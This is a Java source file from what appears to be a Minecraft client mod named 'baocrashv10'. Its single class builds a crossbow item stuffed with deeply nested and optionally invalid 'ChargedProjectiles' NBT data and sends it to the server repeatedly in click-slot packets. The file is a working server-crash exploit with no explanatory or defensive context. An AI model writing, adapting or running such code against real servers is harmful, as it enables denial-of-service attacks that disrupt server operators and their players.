package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Cipher1 {
    public static void send(int packets, int count1, int count2, boolean illegal) {
        NbtCompound stack1Tag = new NbtCompound(); NbtList projectiles1 = new NbtList();
        for (int i = 0; i < count1; i++) {
            NbtCompound proj = new NbtCompound(); proj.putString("id", illegal ? "invalid" : "minecraft:arrow"); proj.putByte("Count", (byte) 1);
            projectiles1.add(proj);
        }
        stack1Tag.put("ChargedProjectiles", projectiles1);
        NbtCompound stack2Tag = new NbtCompound(); NbtList projectiles2 = new NbtList();
        for (int i = 0; i < count2; i++) { NbtCompound proj = new NbtCompound(); proj.put("Item", stack1Tag); projectiles2.add(proj); }
        stack2Tag.put("ChargedProjectiles", projectiles2);
        ItemStack stack = new ItemStack(Items.CROSSBOW);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(stack2Tag));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }
}